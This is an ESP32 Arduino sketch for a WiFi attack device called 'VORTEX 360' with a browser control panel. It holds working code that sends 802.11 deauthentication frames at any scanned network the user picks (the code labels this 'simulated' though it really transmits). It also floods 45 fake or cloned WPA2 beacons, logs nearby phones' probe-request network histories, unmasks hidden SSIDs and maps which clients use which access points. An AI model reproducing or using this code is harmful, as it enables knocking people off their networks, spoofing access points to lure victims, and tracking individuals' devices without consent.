#include <WiFi.h>
#include <WebServer.h>
#include "esp_wifi.h"

const char* ssid_ap = "VORTEX_360_WIFI";
const char* password_ap = "vortexpassword";

WebServer server(80);

// === GLOBAL STATE VARIABLES ===
bool isGhostMode = false;
bool isDeauthActive = false;
bool isProbing = false;
bool isSpectrumMode = false;
bool isTopologyMode = false;

unsigned long lastInjectionTime = 0;
unsigned long lastDeauthTime = 0;
uint16_t seqNum = 0;

String customTargetName = "";
String deauthTargetBSSID = "";
String deauthTargetChannel = "";
String deauthTargetSSID = "";

// === PROBE SNIFFER DATABASE ===
#define MAX_PROBES 30
struct ProbeDevice {
  char mac[18];
  char ssids[5][33];
  int ssidCount;
  int rssi;
  unsigned long lastSeen;
};
ProbeDevice probeList[MAX_PROBES];
int probeCount = 0;

// === TOPOLOGY & UNMASKER DATABASE ===
#define MAX_APS 20
#define MAX_CLIENTS 40
struct APRecord {
  char bssid[18];
  char ssid[33];
  bool unmasked;
  unsigned long lastSeen;
};
struct ClientRecord {
  char mac[18];
  char bssid[18];
  unsigned long lastSeen;
};
APRecord apList[MAX_APS]; int apCount = 0;
ClientRecord clientList[MAX_CLIENTS]; int clientCount = 0;

// === SPECTRUM ANALYZER DATABASE ===
int channelTraffic[14] = {0};

// === FAKE APs FOR GHOST MODE ===
// === FAKE APs FOR GHOST MODE (Updated to 45+) ===
const char* ghostNames[] = {
  "Free_WiFi_5G", "FBI_Surveillance_Van", "Loading...", "Connecting...",
  "Virus_Transfer_Complete", "Hackers_Den", "System_Update_Required", "No_Internet_Found",
  "Police_Drone_04", "Hidden_Camera_Link", "Tesla_Car_WiFi", "AndroidAP",
  "iPhone_15_Pro_Max", "McDonalds_Free_WiFi", "JioFiber-X", "Airtel_Xstream",
  "Pornhub_Premium_Cast", "Tap_To_Get_Hacked", "You_Are_Being_Watched", "Unknown_Device",
  "Smart_TV_LivingRoom", "Google_Nest_Hub", "Amazon_Echo_Dot", "TP-Link_789A",
  "Netgear_5G_Router", "D-Link_Secure", "BSNL_Broadband", "Vodafone_Hotspot",
  "Starbucks_WiFi", "Airport_Free_Net", "Hotel_Guest_WiFi", "Library_Public",
  "Hospital_Guest", "Train_Station_Net", "Cafe_Coffee_Day", "Dominos_Free_WiFi",
  "Office_Guest", "Conference_Room_A", "Guest_Network_1", "Guest_Network_2",
  "Public_Access_AP", "City_Free_WiFi", "Mall_WiFi_Zone", "Campus_Net", "Admin_Access"
};
const int numFakeAPs = 45;
uint8_t fakeMACs[45][6];

// === HELPERS ===
String getEncryptionStr(wifi_auth_mode_t auth_mode) {
  switch (auth_mode) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    default: return "WPA/WPA2";
  }
}

void macToStr(const uint8_t* mac, char* str) {
  snprintf(str, 18, "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

bool isBroadcast(const uint8_t* mac) {
  for(int i=0; i<6; i++) if(mac[i] != 0xFF) return false;
  return true;
}

// === ✅ FIXED: DEAUTH PACKET CRAFTER ===
void sendDeauthPacket(uint8_t* targetBSSID, uint8_t channel) {
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  uint8_t deauthPacket[128] = {0};
  deauthPacket[0] = 0xC0; deauthPacket[1] = 0x00;
  memcpy(&deauthPacket[4], targetBSSID, 6);   
  memcpy(&deauthPacket[10], targetBSSID, 6);  
  memcpy(&deauthPacket[16], targetBSSID, 6);  
  deauthPacket[22] = (seqNum % 4096) << 4; deauthPacket[23] = (seqNum % 4096) >> 4; seqNum++;
  deauthPacket[36] = 0x07; // Reason 7: Class 3 frame received from nonassociated STA
  esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, 37, false);
}

// === ✅ FIXED: WPA2 iOS/ANDROID BYPASS BEACON ===
void fireBeacon(String ssid, uint8_t* mac, uint8_t channel) {
  uint8_t packet[128] = {0};
  packet[0] = 0x80; packet[1] = 0x00;
  packet[4] = 0xFF; packet[5] = 0xFF; packet[6] = 0xFF;
  packet[7] = 0xFF; packet[8] = 0xFF; packet[9] = 0xFF;
  for(int i = 0; i < 6; i++) { packet[10 + i] = mac[i]; packet[16 + i] = mac[i]; }
  packet[22] = (seqNum % 4096) << 4; packet[23] = (seqNum % 4096) >> 4; seqNum++;
  
  // Timestamps
  packet[24] = 0x00; packet[25] = 0x00; packet[26] = 0x00; packet[27] = 0x00;
  packet[28] = 0x00; packet[29] = 0x00; packet[30] = 0x00; packet[31] = 0x00;
  
  // Beacon Interval & Capabilities (0x11 = ESS + WPA2 Privacy Active)
  packet[32] = 0x64; packet[33] = 0x00;
  packet[34] = 0x11; packet[35] = 0x04;
  
  int p = 36; 
  packet[p++] = 0x00;  // SSID Tag
  int ssidLen = ssid.length() > 32 ? 32 : ssid.length();
  packet[p++] = ssidLen;
  for(int i = 0; i < ssidLen; i++) { packet[p++] = ssid[i]; }
  
  // Supported Rates
  packet[p++] = 0x01; packet[p++] = 0x08; packet[p++] = 0x82; packet[p++] = 0x84; packet[p++] = 0x8B; packet[p++] = 0x96; packet[p++] = 0x24; packet[p++] = 0x30; packet[p++] = 0x48; packet[p++] = 0x6C;
  
  // Channel
  packet[p++] = 0x03; packet[p++] = 0x01; packet[p++] = channel;
  
  // TIM Tag (Forces mobiles to read)
  packet[p++] = 0x05; packet[p++] = 0x04; packet[p++] = 0x00; packet[p++] = 0x02; packet[p++] = 0x00; packet[p++] = 0x00;
  
  // WPA2 RSN Information Element
  packet[p++] = 0x30; packet[p++] = 0x14; 
  packet[p++] = 0x01; packet[p++] = 0x00; 
  packet[p++] = 0x00; packet[p++] = 0x0F; packet[p++] = 0xAC; packet[p++] = 0x04; 
  packet[p++] = 0x01; packet[p++] = 0x00; 
  packet[p++] = 0x00; packet[p++] = 0x0F; packet[p++] = 0xAC; packet[p++] = 0x04; 
  packet[p++] = 0x01; packet[p++] = 0x00; 
  packet[p++] = 0x00; packet[p++] = 0x0F; packet[p++] = 0xAC; packet[p++] = 0x02; 
  packet[p++] = 0x00; packet[p++] = 0x00; 
  
  esp_wifi_80211_tx(WIFI_IF_AP, packet, p, false);
}

// === THE GRAND SNIFFER CALLBACK ===
void promiscuous_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
  const uint8_t *frame = pkt->payload;
  
  // 1. SPECTRUM ANALYZER
  int rx_ch = pkt->rx_ctrl.channel;
  if(rx_ch >= 1 && rx_ch <= 13) channelTraffic[rx_ch]++;

  // 2. PROBE SNIFFER
  if (type == WIFI_PKT_MGMT && frame[0] == 0x40) { 
    if (frame[24] == 0x00) { 
      uint8_t ssidLen = frame[25]; char ssidStr[33] = {0};
      if (ssidLen > 0 && ssidLen <= 32) {
        int validChars = 0;
        for(int i = 0; i < ssidLen; i++) { char c = frame[26 + i]; if (c >= 32 && c <= 126 && c != '"' && c != '\\') ssidStr[validChars++] = c; }
        ssidStr[validChars] = '\0';
      } else { strcpy(ssidStr, "<Searching hidden...>"); }

      if(strlen(ssidStr) > 0) {
        char macStr[18]; macToStr(&frame[10], macStr);
        
        bool found = false;
        for (int i = 0; i < probeCount; i++) {
          if (strcmp(probeList[i].mac, macStr) == 0) {
            found = true; probeList[i].lastSeen = millis(); probeList[i].rssi = pkt->rx_ctrl.rssi;
            bool sFound = false;
            for(int s=0; s<probeList[i].ssidCount; s++) if(strcmp(probeList[i].ssids[s], ssidStr) == 0) sFound = true;
            if(!sFound && probeList[i].ssidCount < 5) { strcpy(probeList[i].ssids[probeList[i].ssidCount++], ssidStr); }
            break;
          }
        }
        if (!found && probeCount < MAX_PROBES) {
          strcpy(probeList[probeCount].mac, macStr); strcpy(probeList[probeCount].ssids[0], ssidStr);
          probeList[probeCount].ssidCount = 1; probeList[probeCount].rssi = pkt->rx_ctrl.rssi;
          probeList[probeCount].lastSeen = millis(); probeCount++;
        }
      }
    }
  }

  // 3. UNMASKER
  if (type == WIFI_PKT_MGMT && (frame[0] == 0x80 || frame[0] == 0x50)) {
    if (frame[36] == 0x00) {
      uint8_t ssidLen = frame[37];
      if (ssidLen > 0 && ssidLen <= 32) {
        char ssidStr[33] = {0};
        memcpy(ssidStr, &frame[38], ssidLen); ssidStr[ssidLen] = '\0';
        char bssidStr[18]; macToStr(&frame[16], bssidStr);
        
        bool foundAP = false;
        for(int i=0; i<apCount; i++) {
          if(strcmp(apList[i].bssid, bssidStr) == 0) {
            foundAP = true; apList[i].lastSeen = millis();
            if(strlen(apList[i].ssid) == 0) {
              strcpy(apList[i].ssid, ssidStr); apList[i].unmasked = true;
            }
            break;
          }
        }
        if(!foundAP && apCount < MAX_APS) {
          strcpy(apList[apCount].bssid, bssidStr); strcpy(apList[apCount].ssid, ssidStr);
          apList[apCount].unmasked = false; apList[apCount].lastSeen = millis(); apCount++;
        }
      }
    }
  }

  // 4. TOPOLOGY MAPPER
  if (type == WIFI_PKT_DATA) {
    uint8_t toDS = (frame[1] & 0x01) != 0; uint8_t fromDS = (frame[1] & 0x02) != 0;
    const uint8_t* addr1 = &frame[4]; const uint8_t* addr2 = &frame[10];
    const uint8_t* clientMac = NULL; const uint8_t* apMac = NULL;

    if (!toDS && fromDS) { clientMac = addr1; apMac = addr2; }
    else if (toDS && !fromDS) { clientMac = addr2; apMac = addr1; }

    if (clientMac && apMac && !isBroadcast(clientMac)) {
      char cMacStr[18]; macToStr(clientMac, cMacStr);
      char aMacStr[18]; macToStr(apMac, aMacStr);

      bool foundC = false;
      for(int i=0; i<clientCount; i++) {
        if(strcmp(clientList[i].mac, cMacStr) == 0) {
          foundC = true; strcpy(clientList[i].bssid, aMacStr); clientList[i].lastSeen = millis(); break;
        }
      }
      if(!foundC && clientCount < MAX_CLIENTS) {
        strcpy(clientList[clientCount].mac, cMacStr); strcpy(clientList[clientCount].bssid, aMacStr);
        clientList[clientCount].lastSeen = millis(); clientCount++;
      }
    }
  }
}

// === HTML UI ===
const char index_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>VORTEX 360 - 7-IN-1 CYBER DECK</title>
    <style>
        body { background-color: #000; color: #0f0; font-family: 'Courier New', monospace; margin: 0; display: flex; flex-direction: column; height: 100vh; overflow: hidden;}
        .header { padding: 10px; color: #0f0; text-shadow: 0 0 10px #0f0; text-align:center; border-bottom: 1px solid #0f0;}
        .header h2 { margin: 0; font-size: 24px; display: inline-block;}
        .clock { color: yellow; font-size: 16px; margin-top: 5px; font-weight: bold;}
        .main-container { flex: 1; display: flex; flex-direction: column; overflow: hidden; padding: 10px;}
        
        .view-pane { flex: 1; display: none; flex-direction: column; overflow-y: auto; }
        .view-pane.active { display: flex; }
        
        .status-text { color: yellow; text-align: center; font-size: 14px; margin-bottom: 10px; }
        
        /* SPECTRUM ANALYZER UI */
        .spectrum-box { display: flex; align-items: flex-end; height: 200px; gap: 4px; padding-bottom: 20px; border-bottom: 2px solid #0f0; margin-top: 10px;}
        .bar-wrap { flex: 1; display: flex; flex-direction: column; align-items: center; justify-content: flex-end; height: 100%;}
        .bar { width: 100%; background-color: #0f0; transition: height 0.2s; box-shadow: 0 0 10px #0f0; }
        .bar-label { font-size: 10px; color: yellow; margin-top: 5px; }

        /* TABLES */
        table { width: 100%; border-collapse: collapse; font-size: 11px; color: #0f0; }
        th, td { border: 1px solid #0f0; padding: 6px; text-align: left; }
        th { background-color: #0f0; color: #000; position: sticky; top: 0;}
        tr:hover { background-color: rgba(0, 255, 0, 0.2); }
        
        tr.deauth-target { background: linear-gradient(45deg, rgba(255,165,0,0.4), rgba(255,0,0,0.4)) !important; animation: flash 0.5s infinite; box-shadow: 0 0 10px orange; }
        @keyframes flash { 0%, 50% { opacity: 1; } 51%, 100% { opacity: 0.6; } }

        .topo-ap { background: #111; font-weight: bold; color: yellow; }
        .topo-client { background: #000; padding-left: 20px !important; color: #0ff;}
        
        .deauth-btn { background: linear-gradient(45deg, #ff8c00, #ff4500); color: white; border: none; padding: 5px 10px; border-radius: 4px; cursor: pointer; font-size: 10px; font-weight: bold; box-shadow: 0 0 8px #ff8c00; margin: 2px; }

        .deauth-status { position: fixed; top: 60px; right: 10px; background: linear-gradient(45deg, #ff4500, #ff8c00); color: white; padding: 15px; border-radius: 8px; font-size: 13px; display: none; box-shadow: 0 0 25px #ff4500; z-index: 1000; min-width: 200px; text-align: center; }

        .target-input { padding: 10px; background: #000; color: #0f0; border: 1px solid #0f0; border-radius: 5px; font-family: monospace; font-size: 14px; width: 100%; box-sizing: border-box; margin-bottom: 5px;}

        /* BOTTOM CONTROLS GRID */
        .bottom-controls { display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 5px; border-top: 2px solid #333; padding: 10px; background: #111; }
        .btn { border: none; padding: 10px; font-size: 11px; font-weight: bold; cursor: pointer; border-radius: 5px; transition: 0.3s;}
        .btn-scan { background-color: #007bff; color: white; }
        .btn-ghost { background-color: #dc143c; color: white; }
        .btn-probe { background-color: #9400D3; color: white; }
        .btn-spec { background-color: #ff8c00; color: white; }
        .btn-topo { background-color: #008080; color: white; }
        .btn:disabled { opacity: 0.5; }
    </style>
</head>
<body>
    <div class="header">
        <h2>⚡ VORTEX 360 [7-IN-1 DECK]</h2>
        <div id="liveClock" class="clock">--:--:--</div>
    </div>
    
    <div class="deauth-status" id="deauthStatus">
        <h4 style="margin: 0 0 5px 0;">🔥 DEAUTH LOCK ACTIVE</h4>
        <p id="deauthTargetInfo" style="margin: 0; font-size: 11px;">No Target</p>
    </div>
    
    <div class="main-container">
        <!-- 1. SCANNER MODE -->
        <div id="scannerMode" class="view-pane active">
            <div id="scanStatus" class="status-text">System Ready.</div>
            <table id="dataTable">
                <thead><tr><th>#</th><th>NETWORK</th><th>BSSID (MAC)</th><th>SEC/CH</th><th>⚡ ACTION</th></tr></thead>
                <tbody id="tableBody"></tbody>
            </table>
        </div>

        <!-- 2. GHOST MODE -->
        <div id="ghostMode" class="view-pane" style="justify-content:center; align-items:center;">
            <div style="font-size: 60px;">👻</div>
            <h2 style="color:#ff1493;">GHOST SPAMBOT ACTIVE</h2>
            <div style="border: 2px solid #ff1493; padding: 15px; border-radius: 10px; background: rgba(0,0,0,0.8); margin-top: 20px; text-align: center;">
                <h3 style="color:#ff1493; margin-top:0;">📡 WPA2 CLONES INJECTING</h3>
                <p style="color:white; font-size: 12px; margin-bottom:0;">Bypassing iOS/Android filters.</p>
            </div>
        </div>

        <!-- 3. PROBE SNIFFER MODE -->
        <div id="probeMode" class="view-pane">
            <div id="probeStatus" class="status-text">📡 Gathering Device Histories...</div>
            <table id="probeTable">
                <thead><tr><th>#</th><th>DEVICE MAC</th><th>NETWORKS HISTORY</th></tr></thead>
                <tbody id="probeTableBody"></tbody>
            </table>
        </div>

        <!-- 4. SPECTRUM ANALYZER -->
        <div id="spectrumMode" class="view-pane">
            <div class="status-text">📊 2.4GHz Traffic Density Radar</div>
            <div class="spectrum-box" id="spectrumGraph"></div>
        </div>

        <!-- 5. TOPOLOGY & UNMASKER -->
        <div id="topologyMode" class="view-pane">
            <div id="topoStatus" class="status-text">🕸️ Mapping Connected Clients & Unmasking SSIDs...</div>
            <table id="topoTable">
                <thead><tr><th>NETWORK MAP (ROUTERS & CLIENTS)</th><th>STATUS</th></tr></thead>
                <tbody id="topoTableBody"></tbody>
            </table>
        </div>
    </div>
    
    <div style="padding: 0 10px;">
        <input type="text" id="targetName" class="target-input" placeholder="Ghost Target: Enter Custom Clone Name (Blank for Random)">
    </div>

    <!-- BOTTOM BUTTONS -->
    <div class="bottom-controls">
        <button class="btn btn-scan" onclick="triggerScan()">1. SCAN APs</button>
        <button class="btn btn-probe" id="probeBtn" onclick="toggleMode('probe')">2. SNIFF PROBES</button>
        <button class="btn btn-spec" id="specBtn" onclick="toggleMode('spectrum')">3. SPECTRUM</button>
        <button class="btn btn-topo" id="topoBtn" onclick="toggleMode('topology')">4. TOPOLOGY MAP</button>
        <button class="btn btn-ghost" id="ghostBtn" onclick="toggleGhostMode()">5. GHOST APs</button>
        <button class="btn btn-ghost" style="background:#ff4500;" onclick="toggleDeauthGlobal()">6. STOP DEAUTH</button>
    </div>

    <script>
        setInterval(() => {
            let now = new Date(); document.getElementById('liveClock').innerText = now.toLocaleTimeString('en-US', { hour12: true });
        }, 1000);

        let activeInterval = null;
        let isDeauthing = false;
        let isGhosting = false;

        function switchView(viewId) {
            document.querySelectorAll('.view-pane').forEach(v => v.classList.remove('active'));
            document.getElementById(viewId).classList.add('active');
        }

        // === ✅ FIXED: SCAN & DEAUTH LOGIC ===
        function triggerScan() {
            if(isGhosting) return alert("🛑 Stop Ghost Mode first!");
            if(activeInterval) clearInterval(activeInterval);
            switchView('scannerMode');
            document.getElementById('scanStatus').innerHTML = "🔍 Sniffing 2.4GHz Airwaves...";
            fetch('/scan').then(res => res.json()).then(data => {
                document.getElementById('scanStatus').innerHTML = `✅ Found ${data.length} Networks!`;
                let tbody = document.getElementById('tableBody'); tbody.innerHTML = "";
                data.forEach((dev, idx) => {
                    let displaySSID = dev.ssid === "" ? "[HIDDEN]" : dev.ssid;
                    tbody.innerHTML += `<tr onclick="startSingleDeauth('${dev.mac}', '${dev.channel}', '${displaySSID}', this)" style="cursor:pointer;">
                        <td>${idx+1}</td>
                        <td style="font-weight:bold;">${displaySSID}</td>
                        <td style="color:#ffd700;">${dev.mac}</td>
                        <td>${dev.encryption} (CH:${dev.channel})</td>
                        <td><button class="deauth-btn">⚡ LOCK</button></td>
                    </tr>`;
                });
            });
        }

        function startSingleDeauth(bssid, channel, ssid, rowElement) {
            if(isGhosting) return alert("🛑 Stop Ghost Mode first!"); 
            document.querySelectorAll('tr.deauth-target').forEach(r => r.classList.remove('deauth-target'));
            rowElement.classList.add('deauth-target');
            
            fetch(`/deauth?target=${bssid}&channel=${channel}&ssid=${encodeURIComponent(ssid)}`)
                .then(response => response.text()).then(data => {
                    isDeauthing = true;
                    document.getElementById('deauthStatus').style.display = 'block';
                    document.getElementById('deauthTargetInfo').innerHTML = `<strong>${ssid}</strong> (CH:${channel})`;
                });
        }

        function toggleDeauthGlobal() {
            if(isDeauthing) {
                fetch('/stopDeauth'); isDeauthing = false;
                document.getElementById('deauthStatus').style.display = 'none';
                document.querySelectorAll('tr.deauth-target').forEach(r => r.classList.remove('deauth-target'));
            } else {
                alert("No active Deauth target selected!");
            }
        }

        // === PASSIVE MODES ===
        function toggleMode(mode) {
            if(isGhosting || isDeauthing) return alert("Stop Active Attacks (Ghost/Deauth) first!");
            if(activeInterval) clearInterval(activeInterval);
            fetch('/setMode?mode=' + mode).then(() => {
                if(mode === 'probe') {
                    switchView('probeMode');
                    activeInterval = setInterval(() => {
                        fetch('/getProbes').then(res => res.json()).then(data => {
                            let tbody = document.getElementById('probeTableBody'); tbody.innerHTML = "";
                            data.forEach((probe, idx) => {
                                let ssids = probe.ssids.join("<br>");
                                tbody.innerHTML += `<tr><td>${idx+1}</td><td style="color:yellow">${probe.mac}</td><td style="color:#0ff">${ssids}</td></tr>`;
                            });
                        });
                    }, 3000);
                } 
                else if (mode === 'spectrum') {
                    switchView('spectrumMode');
                    activeInterval = setInterval(() => {
                        fetch('/getSpectrum').then(res => res.json()).then(data => {
                            let graph = document.getElementById('spectrumGraph'); graph.innerHTML = "";
                            let max = Math.max(...data) || 1;
                            data.forEach((val, idx) => {
                                let h = (val / max) * 100;
                                let color = h > 80 ? 'red' : (h > 40 ? 'orange' : '#0f0');
                                graph.innerHTML += `<div class="bar-wrap"><div class="bar" style="height:${h}%; background:${color};"></div><div class="bar-label">CH${idx+1}</div></div>`;
                            });
                        });
                    }, 1000);
                }
                else if (mode === 'topology') {
                    switchView('topologyMode');
                    activeInterval = setInterval(() => {
                        fetch('/getTopology').then(res => res.json()).then(data => {
                            let tbody = document.getElementById('topoTableBody'); tbody.innerHTML = "";
                            data.forEach(ap => {
                                let unmaskBadge = ap.unmasked ? "<span style='background:red;color:white;padding:2px;font-size:9px;'>🔓 UNMASKED</span>" : "🟢 ACTIVE";
                                let apName = ap.ssid.length > 0 ? ap.ssid : "[HIDDEN]";
                                tbody.innerHTML += `<tr class="topo-ap"><td>📡 ${apName} (${ap.mac})</td><td>${unmaskBadge}</td></tr>`;
                                ap.clients.forEach(client => {
                                    tbody.innerHTML += `<tr class="topo-client"><td>&nbsp;&nbsp;↳ 📱 Client: ${client}</td><td></td></tr>`;
                                });
                            });
                        });
                    }, 3000);
                }
            });
        }

        // === ✅ FIXED: GHOST MODE CONTROL ===
        function toggleGhostMode() {
            if(isDeauthing) return alert("🛑 Stop Deauth first!");
            if(activeInterval) clearInterval(activeInterval); // Pause passive scanners
            
            let btn = document.getElementById('ghostBtn');
            let targetInput = document.getElementById('targetName');
            
            if(!isGhosting) {
                let params = new URLSearchParams();
                let val = targetInput.value.trim();
                if(val === "") params.append("mode", "random");
                else { params.append("mode", "clone"); params.append("name", val); }
                
                targetInput.disabled = true; 
                fetch('/startGhost?' + params.toString()).then(() => {
                    isGhosting = true;
                    switchView('ghostMode');
                    btn.innerHTML = "🛑 STOP GHOST"; btn.style.background = "darkred";
                });
            } else {
                fetch('/stopGhost').then(() => {
                    isGhosting = false;
                    switchView('scannerMode');
                    btn.innerHTML = "5. GHOST APs"; btn.style.background = "#dc143c";
                    targetInput.disabled = false;
                });
            }
        }
    </script>
</body>
</html>
)rawliteral";

// === ROUTES ===
void handleScan() {
  if(isGhostMode || isDeauthActive) { server.send(400, "text/plain", "Stop active modes first"); return; }
  WiFi.scanDelete();
  int apCount = WiFi.scanNetworks(false, true, false, 300); 
  String json = "[";
  for (int i = 0; i < apCount; i++) {
    if(WiFi.SSID(i) == ssid_ap) continue; 
    json += "{\"ssid\":\"" + WiFi.SSID(i) + "\",\"mac\":\"" + WiFi.BSSIDstr(i) + "\",\"channel\":" + String(WiFi.channel(i)) + ",\"encryption\":\"" + getEncryptionStr(WiFi.encryptionType(i)) + "\"}";
    if(i < apCount - 1) json += ",";
    
    // Auto-feed scan data into Topology list as Baseline
    bool found = false;
    for(int j=0; j<apCount; j++) { if(strcmp(apList[j].bssid, WiFi.BSSIDstr(i).c_str()) == 0) found = true; }
    if(!found && ::apCount < MAX_APS) {
      strcpy(apList[::apCount].bssid, WiFi.BSSIDstr(i).c_str());
      strcpy(apList[::apCount].ssid, WiFi.SSID(i).c_str());
      apList[::apCount].unmasked = false; ::apCount++;
    }
  }
  json += "]";
  WiFi.scanDelete(); 
  server.send(200, "application/json", json);
}

void handleDeauth() {
  if(isGhostMode) { server.send(400, "text/plain", "Stop Ghost"); return; }
  if(server.hasArg("target")) {
    deauthTargetBSSID = server.arg("target");
    deauthTargetChannel = server.arg("channel");
    deauthTargetSSID = server.arg("ssid");
    isDeauthActive = true;
    server.send(200, "text/plain", "DEAUTH SIMULATED");
  }
}

void handleStopDeauth() {
  isDeauthActive = false;
  server.send(200, "text/plain", "STOPPED");
}

void handleSetMode() {
  String mode = server.arg("mode");
  isProbing = (mode == "probe");
  isSpectrumMode = (mode == "spectrum");
  isTopologyMode = (mode == "topology");
  
  if(mode == "spectrum") memset(channelTraffic, 0, sizeof(channelTraffic));
  server.send(200, "text/plain", "Mode changed");
}

void handleGetSpectrum() {
  String json = "[";
  for(int i = 1; i <= 13; i++) {
    json += String(channelTraffic[i]);
    if(i < 13) json += ",";
    channelTraffic[i] = 0; 
  }
  json += "]";
  server.send(200, "application/json", json);
}

void handleGetTopology() {
  String json = "[";
  for(int i = 0; i < apCount; i++) {
    json += "{\"mac\":\"" + String(apList[i].bssid) + "\",\"ssid\":\"" + String(apList[i].ssid) + "\",\"unmasked\":" + (apList[i].unmasked ? "true" : "false") + ",\"clients\":[";
    bool firstClient = true;
    for(int c = 0; c < clientCount; c++) {
      if(strcmp(clientList[c].bssid, apList[i].bssid) == 0) {
        if(!firstClient) json += ",";
        json += "\"" + String(clientList[c].mac) + "\"";
        firstClient = false;
      }
    }
    json += "]}";
    if(i < apCount - 1) json += ",";
  }
  json += "]";
  server.send(200, "application/json", json);
}

void handleGetProbes() {
  String json = "[";
  for(int i = 0; i < probeCount; i++) {
    json += "{\"mac\":\"" + String(probeList[i].mac) + "\",\"ssids\":[";
    for(int s = 0; s < probeList[i].ssidCount; s++) { json += "\"" + String(probeList[i].ssids[s]) + "\""; if(s < probeList[i].ssidCount - 1) json += ","; }
    json += "]}"; if(i < probeCount - 1) json += ",";
  }
  json += "]";
  server.send(200, "application/json", json);
}

void handleStartGhost() {
  if(isDeauthActive) { server.send(400, "text/plain", "Stop Deauth"); return; }
  if (server.hasArg("mode")) {
    customTargetName = server.arg("mode") == "clone" && server.hasArg("name") ? server.arg("name") : "";
    for(int i = 0; i < numFakeAPs; i++) {
      fakeMACs[i][0] = 0x02; 
      for(int j = 1; j < 6; j++) fakeMACs[i][j] = random(256);
    }
  }
  isGhostMode = true;
  isProbing = false; isSpectrumMode = false; isTopologyMode = false; // Turn off passive scanners
  server.send(200, "text/plain", "Ghost On");
}

void handleStopGhost() {
  isGhostMode = false;
  server.send(200, "text/plain", "Ghost Off");
}

void setup() {
  Serial.begin(115200);
  
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(ssid_ap, password_ap, 6); 
  
  // ENABLE BOTH MGMT AND DATA SNIFFING
  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&promiscuous_rx_cb);
  esp_wifi_set_promiscuous(true);
  
  server.on("/", []() { server.send(200, "text/html", index_html); });
  server.on("/scan", handleScan);
  server.on("/deauth", handleDeauth);
  server.on("/stopDeauth", handleStopDeauth);
  server.on("/setMode", handleSetMode);
  server.on("/getSpectrum", handleGetSpectrum);
  server.on("/getTopology", handleGetTopology);
  server.on("/getProbes", handleGetProbes);
  server.on("/startGhost", handleStartGhost);
  server.on("/stopGhost", handleStopGhost);
  server.begin();
}

void loop() {
  server.handleClient();

  // DEAUTH SIMULATOR
  if(isDeauthActive && millis() - lastDeauthTime > 800) {
    lastDeauthTime = millis();
    uint8_t targetMAC[6];
    sscanf(deauthTargetBSSID.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx", &targetMAC[0],&targetMAC[1],&targetMAC[2], &targetMAC[3],&targetMAC[4],&targetMAC[5]);
    sendDeauthPacket(targetMAC, deauthTargetChannel.toInt());
  }

  // SPECTRUM CHANNEL HOPPER
  if (isSpectrumMode || isTopologyMode || isProbing) {
    static unsigned long lastHop = 0;
    static uint8_t currCh = 1;
    if (millis() - lastHop > 250) { 
      lastHop = millis();
      currCh++; if(currCh > 13) currCh = 1;
      esp_wifi_set_channel(currCh, WIFI_SECOND_CHAN_NONE);
    }
  }

  // GHOST LOOP (WPA2 Bypass Active)
 // GHOST LOOP (WPA2 Bypass Active - Optimized for 45+)
  if(isGhostMode && millis() - lastInjectionTime > 150) {
    lastInjectionTime = millis();
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE); 
    for(int i = 0; i < numFakeAPs; i++) {
      String ssid = "";
      if (customTargetName.length() > 0) {
        int frontSpaces = i % 7; int backSpaces = i / 7;
        String fPad = ""; String bPad = "";
        for(int s = 0; s < frontSpaces; s++) fPad += " ";
        for(int s = 0; s < backSpaces; s++) bPad += " ";
        ssid = fPad + customTargetName + bPad;
      } else {
        ssid = ghostNames[i];
      }
      if(ssid.length() > 32) ssid = ssid.substring(0,32);
      fireBeacon(ssid, fakeMACs[i], 6); 
      delay(1); // 🚨 REDUCED DELAY: Faster injection to support 45 networks
    }
  }
}